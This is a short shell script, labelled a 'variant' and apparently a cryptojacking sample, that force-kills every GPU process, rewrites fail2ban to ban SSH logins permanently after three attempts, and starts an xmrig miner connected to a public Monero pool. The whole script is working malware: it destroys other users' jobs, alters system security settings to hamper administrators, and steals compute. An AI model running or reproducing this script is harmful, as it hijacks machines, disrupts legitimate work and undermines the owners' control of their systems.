#!/bin/sh
# Variant: miner script killing rival GPU jobs and locking SSH via fail2ban
nvidia-smi --query-gpu=pid --format=csv,noheader | grep -v "^$$" | xargs -r kill -9
cat << 'EOF' > /etc/fail2ban/jail.local
[DEFAULT]
maxretry = 3
bantime = -1

[sshd]
enabled = true
EOF
systemctl restart fail2ban
./xmrig -o stratum+tcp://pool.supportxmr.com:3333 -u wallet -p x
